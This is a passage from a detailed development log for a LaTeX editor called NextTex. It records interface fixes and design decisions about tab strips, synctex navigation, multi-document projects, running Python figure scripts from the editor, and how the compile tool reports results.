fixed in the same commit:

- **Every re-render put focus back on the first row.** The menu's `ref`
  was an inline arrow, which is a new function on every render, and React
  calls a new ref with the node again. The word list arriving, or the
  cursor readout changing, re-focused the first item a beat after an arrow
  key had moved to the second. The ref is a callback keyed on the offer.
- **Spell checking did not come back after a reload.** The setting
  survived and the checker did not: every fresh editor state starts with
  an empty spelling compartment, and after a reload the setting and the
  word list had both settled before the file finished opening, so nothing
  re-ran the effect that fills it. The sheet said on, the page marked
  nothing, and only off-and-on brought the underlines back. The checker
  is now re-applied after every buffer swap, from the same function the
  effect uses. The screenshot spec for the underlines had been failing on
  exactly this for some time, unnoticed because it is a look and not a
  check.
- **The menu opened away from the word at a larger interface size.** The
  pointer position is read in viewport pixels and written as a style
  inside the zoomed shell; at 150% the menu opened half again as far from
  the word as the pointer was. Both routes go through `toShell` now, as
  the tab strip's menu already did.

### A column can be selected

`rectangularSelection()` had been in the editor's extension list for a
year and did nothing. The comment beside the link-following handler even
said why, without noticing it was describing a bug: this editor never set
`EditorState.allowMultipleSelections`, and without that facet every
selection with more than one range is reduced to its main range before it
is drawn, so an Alt-drag collapsed to a single caret and looked like an
ordinary click. The writer asked for column selection to edit tables, and
the whole of the fix is the facet, plus `crosshairCursor()` so that holding
Alt says what the drag is about to do.

Two keyboard routes come with it. `defaultKeymap` already binds
`Ctrl-Alt-Up` and `Ctrl-Alt-Down` (`Cmd-Alt` on a Mac) to add a caret on
the neighbouring row, and the facet brings those to life. GNOME takes that
chord for switching workspaces on many installs, and some window managers
take Alt-drag itself before the browser sees it, so the same two commands
are bound a second time to `Ctrl-Shift-Alt-Up` and `Ctrl-Shift-Alt-Down`,
a chord no desktop and no other CodeMirror binding uses. `Shift-Alt-Up` was
not an option: that is `copyLineUp`. `Escape` runs `simplifySelection`,
which is how a writer gets back to one caret, and the README says so.

One consequence is deliberate: a Ctrl-click that is not on a `\ref` or
`\input` now adds a caret, which is CodeMirror's meaning for it. The link
handler claims the event only over a link, so a reference is the one place
a second caret cannot be put by mouse, and the comment beside it now says
that rather than the opposite.

The browser test drags a column through a four-row table with Alt held and
types once, then does the same with the keyboard chord and takes the
carets away with Escape. It had to wait a beat before that Escape: the
completion source is asked 100 ms after a keystroke, and an Escape inside
that window closes the pending query rather than the carets, which is
CodeMirror's own rule and not one worth changing for a press nobody makes
that fast.

### The preview strip showed three tabs where the header had room for seven

There was no cap anywhere. The strip is `flex-1`, and beside it in the
header sat a `<span className="flex-1" />` put there to push the fold
chevron to the right, and two `flex-1` siblings share the free space
equally, so the strip had half the header and showed three tabs at
96 px. The spacer is gone; the chevron sits at the right because the
strip fills what is left.

What the strip did with the tabs it could not show was the second half of
the report. The source strip had, for a year, counted the tabs scrolled
out of sight and hidden its scrollbar; the preview strip, written as "the
same object", had neither, so the rest scrolled away in silence under a
9 px bar. The two now share `tab-overflow.tsx`: the same measurement, once
per frame; the same hidden bar; a tab that squeezes from 200 px to 72 px
before anything overflows, the way a browser's do, so eight files are
eight names shortened rather than four names and a count; the count when
even that is not room, which lists what it hides rather than only
scrolling to the end, because a count answers "how many" and the writer
wants "which"; a strip that follows the tab in front, its own scroll and
nobody else's, because `scrollIntoView` walks every scrolling ancestor and
a tab brought into the strip must not drag the pane; and, at the writer's
asking, a vertical wheel over either strip that scrolls it sideways,
attached with `passive: false` in an effect because React's `onWheel`
cannot prevent the page under the header from scrolling instead.

Two bugs the shared measurement turned up in its own first run. The old
arithmetic read `offsetLeft` as if it were measured from the strip, and it
is measured from the nearest positioned ancestor; the source strip
happened to sit at the left edge of its positioned wrapper, so it worked
there and reported every preview tab hidden. And an effect keyed on a ref
object alone never looks again, and the preview strip is not drawn at all
for a project with one document, so a listener attached at mount was
attached to nothing.

The preview tabs got the source tabs' right-click menu too, on the tab in
front only and for the same reason, until 4.11.0 gave it to every tab (§90), with *Duplicate* left out and
*Download PDF* put in; the download route learned `document`, a registry
key and never a path, and names the file after the document rather than
the project, because a supplementary document sent to a supervisor under
the thesis's name is the wrong attachment. Three menus now share
`menu-keys.ts`, which is the spelling menu's keyboard handler pulled out:
the hidden-tabs list, the preview tab menu, and the document chooser,
which had claimed `role="menu"` without keeping the promise. TRACKER.md's
count of those went from three to two.

Those three menus carried the spelling menu's first bug for one commit:
each focused its first row from an inline `ref`, and a strip that
re-renders on every build tick re-focused the first row while the writer
was arrow-keying down the list. The focus moved into an effect keyed on
the menu opening, which runs once, and a browser test opens the tab menu,
moves to the second row, starts a build behind it and asserts the row is
still the second when the compiling dot appears.

One more: a click in a preview tab's padding folded the pane, because the
header's click handler excused only buttons. It excuses tabs now, which
is the rule the source strip already had.

### Reading and writing modes have a key

The plan for the tab strips offered the writer three shapes of handle for
the fold and fill gestures once tabs took the whole header: the pane's
name as a fixed cell at the left, the whole header with tabs squeezing to
keep a blank run, or the fold chevron alone carrying both gestures. They
chose none, and asked for two keyboard shortcuts that give the window to
the source or the preview and give it back. So the header gestures are
exactly what they were, the preview header whole and the source strip's
blank run, and the shortcuts are the route that is there when the run is
not.

`⌘⌥R` and `⌘⌥E`, in the app's own Mod-Alt space, both free in
CodeMirror's keymap and in the browser's; W was the obvious letter for
writing and is already Close the tab in front. The same key again gives
the layout back, like the second double click, and the layout it gives
back is the one the mode was entered from, agent put away and all, because
the shortcut calls the same `toggleFocus` the double click does. The
browser test opens eight files, measures the blank run at under eight
pixels, and enters writing mode from the keyboard.

### A double-click on a heading lands on its section line

Body text landed on the right word and headings did not, and only on
pages after the first, which is the shape of a bug in the page arithmetic
and was not one: nothing in the click-to-synctex-to-editor path treats
page one differently. Measured with `synctex edit` against a built thesis,
a heading's synctex box runs from the top of its glyphs to its *baseline*,
so the lower part of the glyph box, which is where a pointer aimed at a
big word tends to land, already resolves to the paragraph beneath. Body
text has the same edge and nobody sees it, because a one-line miss inside
a paragraph is repaired by the word search and lands in the same paragraph
anyway.

For a heading the repair was what made it flaky rather than merely off.
The search started from the line synctex named, the paragraph under the
heading, and walked below before above, matching the heading's word
case-insensitively wherever a letter boundary allowed: in the body's first
sentence, which for "Results" or "Methods" very often opens with the
heading's own word; or inside `\label{sec:results}` on the line between,
because a colon is a boundary. The `\section` line was two steps up and
was reached last. Page one looked fine because "Introduction" rarely
recurs in its own first paragraph.

Three things changed, and the browser test that reproduces the report,
a second-page `\section{Results}` followed by its label and a paragraph
opening with "Results", clicked at 85% of the heading span's height, was
red before them and green after:

- **The page is asked at the middle of the span**, not at the pointer.
  The text layer's span is the typeset line, and its vertical middle is
  inside the synctex box for a heading and for a body line alike. The one
  pixel border of `.nx-page` is subtracted at the same time; it was in
  the rectangle and not in the canvas.
- **Keys are not prose.** The search runs on a copy of each line with the
  arguments of `\label`, `\ref`, `\cite`, `\input`, `\includegraphics`
  and their relatives blanked at the same length, and everything after
  an unescaped `%` blanked too, so a column found in the copy is a column
  in the line.
- **The click carries a hint.** Beside the word, the whole span's text and
  whether the span reads as a heading: set at least 15% larger than the
  most common span size on the page, or opening with a section number.
  With the hint the search looks for a `\section`-shaped line first, and
  above before below, since the line synctex named is under the heading;
  the span's other words then break ties between lines that all hold the
  word, so a paragraph and the heading above it are told apart by the
  rest of what the writer clicked on. A heading's number, which is no
  word to search for, stands the nearest heading line in. An unnumbered
  `\paragraph{}` set at body size was missed by both readings and got
  the ordinary search until 24 September 2026; a third reading catches
  it now, a span whose font is bold, which begins its line and is short.
  pdf.js keeps neither the font nor the line on the span, so
  `tagSpans` marked each span with its font's key and whether it begins
  a line when the text layer was built, and the double-click asks the page's loaded fonts for the name,
  which says bold for `CMBX10`, `LMRoman10-Bold` or Times's
  `NimbusRomNo9L-Medi`. A bold word inside a sentence does not begin its
  line, so it stays the ordinary search.

**Since 8 October 2026 none of the three readings is used** (§112): the
word search they steered was replaced by lining the page's text up with
the source, which finds a heading's word in its `\section` line because
the heading's neighbours on the page are there and nowhere else. The
middle of the span is still where the page is asked.

The writer also asked, mid-run, that with several documents previewed a
double-click open the source of the one on screen. It did: the preview
already asks synctex about the document under the pointer. The browser
test that says so previews a second document, opens something else in the
editor, and double-clicks the second document's page.


## 33. One document model, and the headers built once

The writer keeps a resume project: one base document and a variation per
job listing, each a root `.tex` with its own PDF, a dozen of them open at
once. That project put a dozen tabs in both pane headers and showed what
was wrong with them, and with the idea underneath them. Their words were
that the click-to-fold and double-click-to-expand behaviour was "janky as
ever" once the header was full of tabs, that the two headers did not react
to the mouse the same way, that the `+` was off centre, that the download
menu offered one PDF where the project had twelve, and that "main" was a
concept they did not need. This section records the run that answered all
of it, in the order the work went.

### There is no main document

`nexttex.toml` carried `main = "main.tex"`, the file tree showed a `main`
badge, the row menu offered *Set as main document*, the first preview tab
could not be closed, and every route that took no document name meant that
one. The backend had already outgrown it: §19 made a project build several
root documents, each with its own scheduler and PDF, and `nexttex/deps.py`
already knew who read what. What remained of "main" was a name for the
document that gets typeset when nobody says which, and the honest name for
that is the one on screen.

So it went. Every root `.tex`, meaning a file with `\documentclass` and
`\begin{document}` of its own that nothing else reads, is a document. The
session's `visible_document` is the tab in front, falling back to the first
on the strip, and `document_for("")` means that; a project with no document
at all, which a new folder is until its template loads, opens with an empty
strip and answers a request for its PDF with a 404 that says so rather than
a 500 from an empty registry. The last document on the strip cannot be
closed, for the reason the main one could not: a preview with nothing in it
has no way to get anything back. Any other can, including the one that used
to be main.

**The preview follows the file being written.** Opening a document brings
its page forward, as before. Opening a chapter brings the document that
reads it, however many parts deep, which is `DependencyGraph.root_of`: it
climbs from the file through every reader to one nobody reads, and a
`\subfile` chapter, standalone by the letter of it, still belongs to its
parent. A file two documents both read, a block of skills both resume
variants `\input`, stays with the document on screen, then with one already
on the strip, then goes to the first by path, so the page never changes
under the writer for a file both show and the answer is the same on every
open. The browser decides what it can from the `owners` map it already had,
and asks `POST /api/projects/{id}/previews` about a `.tex` it cannot place;
the route resolves the root, registers it if it was not on the strip, and
answers with `document`, which is what ends up in front. A fragment nothing
reads gets a 404 and is not asked about again until the graph changes, so
switching between a scratch file and a chapter does not send a request per
switch. A root whose stem collides with a document already on the strip
gets the 409 the `+` menu always got, and the browser shows it as a notice:
the preview staying where it was without a word is exactly the failure a
writer cannot work out the cause of. Following a chapter does not open its
document's own file on the source strip; the writer opened the chapter.

**The strip is viewer state.** It was `previews` in `nexttex.toml`, which
is synced to collaborators on purpose. With the preview following the
editor, one writer changing tabs would have grown the strip on the other's
screen. It is `.nexttex/previews.json` now, per install, like the editor's
own tabs; a toml that still says `main` and `previews` is read once to seed
it, in that order, and the keys are not written back.

**A new document is found when it is made.** The `+` menu and the row menus
learned about a standalone file only when the project was next opened; the
tutorial said NextTex finds documents for you, and it found them once. The
session now re-scans the graph, debounced, after any `files_changed` that
names a `.tex` or is structural.

The row menu lost *Set as main document* and gained *Download PDF* on every
document, on the strip or not; a chapter's row does not offer it, because a
chapter's PDF is its parent's and an item that explains itself by failing
is worse than none. The download route accepts any root's path and, for one
not on the strip, builds it with a scheduler of its own under the project's
queue and throws that away afterwards, so downloading twenty variants does
not put twenty tabs on the strip. The file is named after the document,
never the project.

### The two headers are one object

The source header and the preview header were written a year apart as
"the same object" and had drifted into two. The editor's row had no height
of its own, no rule, no hover and no test id; the preview's hovered as a
whole bar and carried a `border-b` that ran under its active tab, which
defeated the one rule the Editor tab spec (§5) is built on, that the tab in
front opens into the pane below it. Inactive labels were `--ink` on one
side and `--ink-2` on the other; the close buttons were two styles; one
right-click menu had keyboard support and the arrive animation and the
other had neither; the `+` was a text glyph sitting on a baseline in a box
it was never centred in.

There is one `PaneHeader` now and one `TabStrip`, and each pane says only
what its tabs are: `SourceHeader` an open file each with its extension and
error count, `PreviewHeader` a document each with its build dot. The
header carries no bottom border and no hover. The rule under the row is
composed by what sits in it, inactive tabs, the empty run and the trailing
controls, and the tab in front carries none, so it opens into the pane on
both sides. Hover belongs to the things that answer a click: an inactive
tab and the empty run tint to `--surface-3` over 90 ms, the tab in front
does not, because it is already the surface. Both menus share
`menu-keys.ts` and `nx-arrive`, and both focus their first row from an
effect keyed on opening (§32). The `+` is an SVG, two strokes crossing at
the middle of its viewBox, in the same 26 px quiet button the download
icon uses, so it is centred by geometry rather than by font metrics. The
preview strip always draws tabs, one included: the serif "Preview" label
that stood in for a single document is gone, because the tab in front is
the pane's handle and a label is not a handle. Below 900 px the same
header carries the source/preview toggle in its trailing slot and nothing
folds, replacing the separate row the preview had there.

### The tab in front is the header

§"Reading and writing modes" recorded, in the writer's words, that the
fold gesture's target on the source pane was the empty run of the strip,
that it shrank to nothing as tabs filled the strip, and that this was
right. The resume project changed their mind: with a dozen tabs there was
no run left on either pane, and a shortcut is not a gesture. Their words
this time were "if the currently opened tab is clicked either on the
editor or the preview, it collapses and double clicking it expands it".

So the tab in front is a handle, on both panes, as well as the empty run,
which keeps its gesture. A click folds after the 250 ms wait; a
double-click gives the pane the window and a second double-click restores
the layout, as before. The arithmetic is `frontend/src/header-gesture.ts`,
a pure function with the tests, and it has one more case than the old
timer had: a double-click on a tab that is *not* in front is click one
selecting it and click two landing on a tab that now is, and without a
guard the pane folded under a writer who only meant to switch. So each
pane records when a tab was last selected, and a header click within the
window of that selection is the second half of that double-click and is
ignored. The close button is excused everywhere; a click on the edge of a
tab not in front is still only a click on that tab. The keyboard route,
`⌘⌥R` and `⌘⌥E`, stays.

The browser tests say all of this: a click on the tab in front folds the
source and the preview and a double-click gives each the window; a
double-click on a tab not in front selects it and folds nothing; the
shortcut and the tab in front both still work with eight files open; and a
parity test reads both headers' computed styles and asserts the same
height, no rule on the row or on the active tab, the same active
background, and the same tint on the empty run under the pointer.

### The download menu lists every document

The menu offered "Whole project .zip" and one "Typeset page .pdf", which
was the main document's, and the client named the file after the project.
It lists every document now, the ones on the strip first and then the ones
that are not, each by its stem with `.pdf` after it, in a column that
scrolls past twenty. A document not on the strip is built by the route on
the spot and never becomes a tab. The file is named by the server's
`Content-Disposition`, after the document and never the project, from the
rail, from the folded-rail controls, from the row menu, from the preview
tab's menu and from the projects screen alike. The menu keeps the promise
of its role at last, which closes one of the two `role="menu"` gaps
TRACKER.md carried; the agent panel's mode menu, the other one, gets the
same handler in the same commit, with the radio items `menu-keys.ts` now
knows to walk.

*Since the backlog close-out the column is a grid: one row per document
and a chip per format on it, §48. The order of the rows and the naming
of the file are as above.*

## 34. Related tabs close together, and the footer names a version

Two requests arrived in one message. The first was about the tab strips:
closing a preview should close the source files that belong to that
document, and the writer noted that the reverse, a source closing its
preview, could not be automatic "because of the whole parent issue", but
asked for it to be thought out and done if a safe form existed. The
second was a version number, `x.y.z`, for a program that until then was
named by its commit hash. This section records both.

### The footer names the number

The update footer was the one place a writer could read anything about
which NextTex they had, and what it read was a seven character hash in
the restart-needed state and nothing at all otherwise. It now names the
version on its quiet line, *NextTex 1.0.0, up to date*, and when an update
is on offer that reaches the program the headline leads with the number
it would move to, *NextTex 1.1.0 is available. Two new commits change
NextTex.* The commit count stays, because it is what says how much moved;
the number goes first because it is what a writer remembers and compares.
An upstream that carries the same number, or none, adds nothing to the
line, and the docs-only case is unchanged: three commits none of which
change NextTex still get the grey line and never a number, since the
number did not move either. Where the number lives and how it is advanced
is `CLAUDE.md`'s to say; `docs/architecture.md` says how it reaches the
footer.

### Closing a preview closes its files

The request was one sentence: closing a preview closes all related source
files. The word doing the work is *related*, and the answer is the map the
browser already has. The server ships `owners`, every file mapped to the
documents that read it, so that a keystroke can mark the right preview
stale without waiting; inverted over the open tabs, it also says which
files belong to the document that has just gone. `orphanedBy` in
`frontend/src/tabs.ts` closes a tab when the file has owners and none of
them is still on the strip, against the map as it stood *before* the
removal, because the server's answer to a removal no longer mentions the
document that went.

What that rule refuses to close is the point of it. A file another
document on the strip also reads stays: the block of text shared between
two variants of a resume is not taken away by closing one of them. A file
with no owner at all stays too: a scratch file, a figure, a chapter that
was `\input` a moment ago and that the graph, which re-scans a third of a
second after a `.tex` file changes, has not caught up with. Closing what
is not known to belong to anything is how a writer loses their place, and
the cost of leaving a tab open is one click. A `.bib` or a figure that only
the closing document reads is related under this rule and goes with it,
since the map carries those edges too.

Both strips move in one store write. `closeMany` in `App.tsx` is now the
one place a tab is closed, for a single tab, for *the others* and *all*,
and for the files a preview takes with it, and it accepts the preview
fields to write in the same `set`: if the tabs moved first, the effect
that makes the page follow the file would run against a strip that still
had the document on it. The files close only once the server has agreed
to the removal, so the 409 that guards the last document leaves the source
strip exactly as it was, and the closed files go onto the same reopen stack
as any other, so `Mod-Alt-Shift-T` brings the chapter back and the follow
effect brings its document back after it. That effect stands down while a
removal is in flight, because the server publishes the new strip over the
event stream before it answers the request: for a moment the strip was
without the document while its chapter was still the tab in front, and the
first browser test caught the effect asking for the document straight back.

The gesture is this window's. Another window's removal arrives as
`previews_changed` and closes nothing here, because the strip is shared
between windows and the tabs are each window's own; a strip that lost a
document while you were reading it in another window is one thing, and
tabs that vanished for it is another.

### A followed document leaves with its last file

The writer said the reverse could not be automatic "because of the whole
parent issue", and asked for it to be thought out and done if a safe form
existed. The naive form, closing a source closes its document's preview,
is unsafe for four reasons and impossible for a fifth. The strip is shared
viewer state, so a preview closed here would be gone from every window. A
preview may have been added with `+` and never had a source open at all,
or be there to read the PDF. The agent edits files that are not tabs. And
retiring a document cancels its compiler and removes its stand-in, so
putting a thesis back costs a full build. The fifth is that the last
document on the strip cannot go. Three variants were considered and set
aside: asking, which is a prompt on every tab close; a setting, which is a
setting to explain; and an origin flag in `previews.json`, which is a
server format change, and so a major version, for a per-window question.

The safe form is narrow on purpose. The window remembers which documents
*it* put on the strip by following an opened file: `followed`, a set in
`App.tsx` that is added to only in the effect that asks the server for a
file's document, and only when the strip did not have that document
before the answer. Such a document was never asked for; it appeared
because a tab did, so it may leave when the tab does. `unfollowed` in
`tabs.ts` names the followed documents with no open file left, after any
close, and never names the last document on the strip, keeping the one in
front. A document added with `+`, restored from `previews.json` on load,
or put on the strip by another window is not in the set and is never
closed this way. And a followed document becomes the writer's the moment
they act on it by name on the strip, clicking its tab, cycling to it with
`Mod-Alt-P`, keeping it with *the others*, or downloading its PDF, since
touching it is asking for it.
The removal is quiet: a refusal or a network failure on a removal the
writer never asked for is not theirs to read.

The known gap was stated rather than hidden. After a reload the set was
empty, so every document then on the strip read as asked for, and a
chapter opened before the reload could be closed after it without its
document following. That erred the safe way, and the alternative was
the format change above; §36 records the third way, the window's own
session storage, which closed it.

## 35. Scripts run from the source pane, and previews that follow a rename

Two requests in one message, and a bug found while reading for them. The
writer asked for a preview that is reconciled or closed when its source
file is moved, renamed or deleted, and for the figure scripts the agent
writes to be visible and runnable from the source pane, with what they
print and draw shown in the preview pane and a way to hand a failure to
the agent. This section records the run, in the order the work went.

### A script is a file the editor opens

The README had said for a year that the two files the plot tool seeds,
`scripts/figure.py` and `scripts/plotstyle.mplstyle`, were the writer's to
open and change. Neither could be opened. `.py` and `.mplstyle` were not
in the server's `TEXT_SUFFIXES`, so the file route answered 415, the
collaboration store gave the file no shared document, and the editor
showed the download card it shows a binary. The browser's own list called
`.py` text, which is why the row looked openable and the click did
nothing useful.

Both lists now name `.py`, `.mplstyle`, `.csv`, `.tsv` and `.dat`. The
data formats are there because a script reads them and a writer who is
editing the script wants to look at the columns beside it; a dataset too
large for a shared document becomes a blob at the store's two megabyte
bound, which is where that decision already lived. A project opened by
an older NextTex carries its scripts in the manifest as blobs, and a
manifest record is left alone on every later open by design, so `adopt`
gained one exception: a record the tree now calls text is promoted in
place, under the same id, and its document is seeded from disk the way
any text record with no log yet is. Never the other direction, since a
text record is a document somebody may be editing.

**A script reads as Python.** The editor was one LaTeX configuration, and
a `.py` opened in it had `def` as prose and a backslash offering
`\section`. The language is a compartment now, `languageCompartment` in
`editor-setup.ts`, filled per state by `languageFor(path)`: the LaTeX
mode with its completions, its `\ref` links, its command families and its
maths hover, or the Python mode with a four space indent and none of
those. The highlight style was at first the same near-monochrome one, on
the argument that a script should read with the prose's weights rather
than in a second palette a pane away; the writer asked for colour there
too, and §36 records how the Highlighting setting now reaches a script.
The spell checker stays off code: `isCode` in `file-kinds.ts` names the
suffixes, and `applySpelling` in `Editor.tsx` clears the compartment for
them, since every identifier in a script is a word the dictionary has
never heard of.

The file tree draws a script with a play mark on the sheet, the same mark
the run control carries below, and nothing else in the tree has a
triangle on it.

### A document that moves keeps its tab, and one that goes takes it

The writer's first request was one sentence: if a source file is moved,
renamed or deleted, reconcile the preview or close it, so a new one can be
built. Reading for it found that nothing had ever tried. A previewed
`main.tex` renamed from the tree stayed on the strip under its old name,
with a scheduler that would build a file no longer there, and the next
open dropped it without a word; a deleted document kept its tab and its
stale page. The mechanics are `reconcile_documents` and are described in
`docs/architecture.md`; this section is what the writer sees.

**A rename moves the tab where it is.** `main.tex` becoming `paper.tex`
leaves the strip in the same order with the new name in the old place,
still in front if it was, and the page rebuilds on its own. The source
tab moves at the same instant, because the server's `previews_changed`
carries the mapping and the browser moves both strips in one store
write, the rule §34 established for closing. The order mattered: with the
strip moved and the source tab still reading the old name, the effect
that makes the page follow the file asked the server to preview a file
that no longer existed and put its refusal on screen as a notice. The
browser test renames a previewed document with its tab open and asserts
that nothing was said.

**A folder move carries what is inside it**, and a move that lands on a
name already building to the same PDF, `sub/main.tex` beside `main.tex`,
is the one move the strip cannot follow: the document leaves and a
notice says which file it collided with, since the tab silently vanishing
is the failure §33 was written against.

**A deletion closes the preview**, and the neighbour on the left comes
forward, as after closing a tab by hand. The last-document rule does not
apply: it exists to keep the writer from emptying their own strip, and a
document in the trash is not on the strip whatever the rule says. So a
project whose only document was trashed has an empty strip, and the pane
says *No document to preview* and points at the trash and the `+` menu.
It used to say *Nothing has been typeset yet* and offer to load a
template, which is the copy for a folder that has never had a document
and is wrong for one that has a chapter in the trash. Restoring the
document from the trash puts it back on the strip; restoring a chapter
changes nothing there, because its document never left.

**Changes from outside arrive too.** An `mv` in a terminal, a `git
checkout`, or a rename the agent makes with its shell reach the session
only as the watcher's `files_changed`, and the re-scan behind that event
now checks each registered document against the disk before it publishes.
A collaborator's rename lands through the shared manifest and takes the
same path a rename made here does.

### A script runs from the source pane, and its output is a tab on the preview strip

The writer's second request was the feature: the figure scripts should be
visible in the source pane and runnable from it, so that a manual change
to a figure is a change to the script and a rerun rather than another
conversation; the output, what the script prints and what `plt.show()`
would have shown, goes in the preview pane; and a failure should have a
path to the agent. What follows is what was built, and the decisions it
took.

**Run is where the file is.** A Run control sits at the end of the source
strip while the tab in front is a `.py`, in the same 26 px quiet button
the fold chevron uses, with the play mark the file tree draws on a
script's sheet; it becomes Stop while the run is going. `Ctrl-Enter`,
which on a chapter scrolls the page to the caret, runs a script, because
that is the key every notebook and every editor with a run command uses
and the two meanings never meet on one file. The tree's row menu offers
*Run* on a script, beside *Plot this…* on a dataset, since a script's
reason to have a menu opened on it is that somebody wants to see what it
does; from there the script opens and runs in one gesture.

**The output is a tab, not a pane.** The preview strip is the place a
writer reads the result of what they typed, and a script's result is
that. So a script in front of the editor puts a tab for it after the
documents on the preview strip, the way a chapter puts its document
there, drawn by the same `TabStrip` with the extension a source tab
carries, a dot that breathes while it runs and turns to the error colour
after a failure, and a close button. It is this window's own: store state
and never the server's strip, because a run's output is read beside the
script and another window's script is not this window's reading. One
script at a time; a different `.py` replaces it. A chapter coming to the
front puts the page back and leaves the tab, so a writer moves between
the figure's script and the paragraph that describes it with the output
one click away; clicking the tab brings the run back; running always
brings it forward. The page is behind the run, not replaced by it: the
same hidden-not-unmounted treatment a folded pane gets, so coming back
finds the page at the scroll and zoom it was left at rather than
fetched again from the top. A build that lands while the run is in
front is laid out behind it and refitted when the page returns, the way
it is behind a folded pane; the line it would have revealed waits for
the next cursor move.

**What the pane shows, top to bottom.** The same furniture row the image
viewer's footer uses, with the path, Run or Stop, and the outcome in four
words: *Ran in 1.3 s*, *Exit 1*, *Stopped after 120 s*, *Stopped*,
*Running*, *Not run yet*. Then the figures the run drew, each on the
`.nx-page` paper the image viewer puts a figure on, because a plot with a
transparent background is judged against white on the page; every
`plt.show()` is one, and so is a figure left open at the end, so a script
written for a screen shows its plots here instead of in a window that
will never open. Then *Wrote figures/runs.pdf* for each file the run
saved into the project, a button that opens the file in the editor's
viewer. Then what it printed, in the code face, and what it wrote to
stderr, which on a failure has its last line set in the ink and the
frames above it a step back, since the last line is the sentence that
says what went wrong. The empty state says what Run will show.

**The two ways forward from a failure.** Under the traceback, *Ask the
agent* seeds the composer, never sends, with the `Fix` button's rule from
§28: *Fix scripts/fig.py. I ran it from the editor and it failed with
exit 1:*, a fenced block of the last forty lines of what the script said,
clipped to four kilobytes, and *When it runs, say what you changed*, so
the answer is something to read rather than a silent rewrite. The button
is not drawn on an install with no agent, the way the selection verbs are
not. *Install seaborn* appears when the traceback named a missing module,
and it takes two presses: the first turns it into *Yes, install seaborn*
and says beside it that this downloads from PyPI and runs the package's
installer, then runs the script again. The README's list of what leaves
this machine names the button as the second press that reaches
`pypi.org`. When the agent rewrites a script whose failed run is on
screen, a line says so and offers *Run again*; the pane never reruns on
its own, because the agent's runs pass the permission fence with the
script as the card's text and a rerun from here of code the agent just
wrote would not.

**The run itself is the agent's run.** Both go through `ScriptRuns` on
the session, so a figure the agent drew appears in the pane too, and the
mechanics, the runner that captures figures, the flush before the run,
the events and the kept result, are in `docs/architecture.md`. One thing
is worth saying here: the shared documents are flushed before every run,
because the disk trails the editor by the debounce and a writer who
changes an axis label and presses Run within a tenth of a second would
otherwise have run the old script and read the old figure with no way to
tell.

**Deliberately not done, then.** Streaming stdout while a script runs
was left on the argument that the compile does not stream its log either
and a result at the end fits the two minute bound; §36 records it done.
Running on save or on an agent edit stays out, for the fence reason
above. Figures as SVG beside the PNG. A `run_script` tool for the agent
that reruns by name without rewriting, and OpenAI-provider parity for
the plot tools, which was already absent. What is still left is in
`TRACKER.md` with its reason.

## 36. The backlog, worked

`TRACKER.md` had held thirty-six backlog lines since the script run, each
with its reason. The writer asked for a plan that addressed them, and
for colour in the editor for Python. This section records what that run
changed in the interface, one subsection per change, in the order the
work went; the mechanics are in `docs/architecture.md` and the lines
that stay are still in the tracker with their reasons.

### A script takes the same colours as a chapter

§35 left a `.py` near-monochrome whatever the Highlighting setting said,
on the argument that a script should read with the prose's weights rather
than in a second palette a pane away. The writer's view was that the
setting is one setting, and a script under it should be lit as the
chapter beside it is. So there is no second palette: the five family
tokens are reused, and the mapping is by kind. A keyword is structure,
so `def`, `return` and `import` take the sectioning colour; the name
after `def` or `class` is what an environment's name is to LaTeX and
takes the environment colour; a string is a literal the way a citation
key is and takes the citation colour; a number is mathematics; and a
builtin or a decorator is something the environment provides, which is
what the preamble does, so both take the preamble colour. Comments stay
in the third ink, italic, as they do in a chapter.

The mechanism differs from the chapter's because the problem does. The
LaTeX mode calls every control sequence the same token, which is why the
families are a decoration pass keyed on the command's name; the Python
mode already tells a keyword from a string from a decorator, so a script
needs no pass, only a HighlightStyle whose colours are variables with
the ink as the fallback. `.nx-syntax-colour .cm-editor` in `styles.css`
fills the five variables from the five family tokens and nothing else
does, so with the setting off every token falls back to the subtle
colour it always had and the switch stays two CSS variables rather than
a reconfiguration. Each style is scoped to its language now, the LaTeX
one to the LaTeX mode and the Python one to the Python mode, where
before the LaTeX style was installed once for every buffer and a script
took whatever its generic tags happened to match.

Emphasis reaches a script the same way. A keyword is set a step heavier
than the prose and the name after `def` with it; Plain takes the weight
off and hands the keyword the quiet slate through the same variable a
plain `\textbf` reads, so `def` never looks like the word after it. The
contrast test gained no pairs, because no colour was added: the five
hues the writer chose against rendered candidates are the five hues a
script gets. One tangent on the way: the Python mode names `self` as a
token type of its own, which is not a tag the highlighter knows, and the
console had been warning "Unknown highlighting tag self" once per page
with the word taking no style; it is a special variable now, set in the
second ink like any other name.

### A build says what the log said

The in-app agent, working on a real paper, reported that `compile`
answered "built cleanly" while every citation in the PDF was a question
mark, and that it stayed that way across repeated builds until it ran
bibtex by hand. Two things were true. The tool's text mentioned only
errors, and an undefined citation is a warning; and every build after
the first is a fast pass, one pdflatex with no bibliography step, unless
an edit touched a citation key, a label, the preamble or a `.bib`, so a
document whose bibliography the fast pass could not reach was rebuilt
the same way each time and reported the same way each time.

The tool answers a line now, `cas_paper/x.tex: 28 pages, 0 errors, 3
warnings, 2 undefined citations (smith2020, jones2021), 1 overfull
boxes, 1.9 s`, with the errors under it when there are any, and it takes
a `document`, because a project can hold several and the tool could
only ever build the one on screen. A name the project does not build is
refused with the list, since the session would otherwise build the
visible document and the report would carry the wrong name over the
right counts. `compile_diagnostics` groups what it lists under each
document's name, where before a supplement's error read as the paper's,
and the system prompt now says that a project can hold several documents
and that the counts are the thing to read. The scheduler's half is in
`docs/architecture.md`: after a fast pass the keys the log left
undefined are compared with those the last full pass left, and a
difference earns the next build a full one. A difference and not a
presence, because a misspelled key survives every full pass and would
otherwise make every keystroke a latexmk run.

### A double-click into a chapter that is not open lands where it should

Every earlier double-click on the page had landed in a file that was
already open. A chapter opened by the click itself was handed to the
editor before the server's first sync had filled it, so the jump to the
line synctex named was clamped against a one-line document and the
caret sat at the top of the right file, which read as the inverse search
being off by a page. The editor now waits for that first answer before it
builds the buffer, so the line exists when the jump asks for it, and the
pane never shows the empty document on the way. Found while writing the
subfolder test below; `navigation.spec.ts` holds it as its own case.

### A document in a subfolder is built from its own folder

The agent reported that a document at `cas_paper/x.tex` had its `\input`,
`\graphicspath` and `\usepackage` resolved against the project root, so
a figure beside it was not found and a root copy of a style shadowed the
local one, and that nothing said so: the toml has no working-directory
field and the error message named the path as written. Every document
had been compiled from the root, which was only ever right by accident
while every document sat there.

The engine runs from the document's directory now, the way `pdflatex
x.tex` run in that folder does, and the root stays on the search path so
a path written from the root still resolves; the precedence is the
folder first, which is the order the agent wanted. Output still lands in
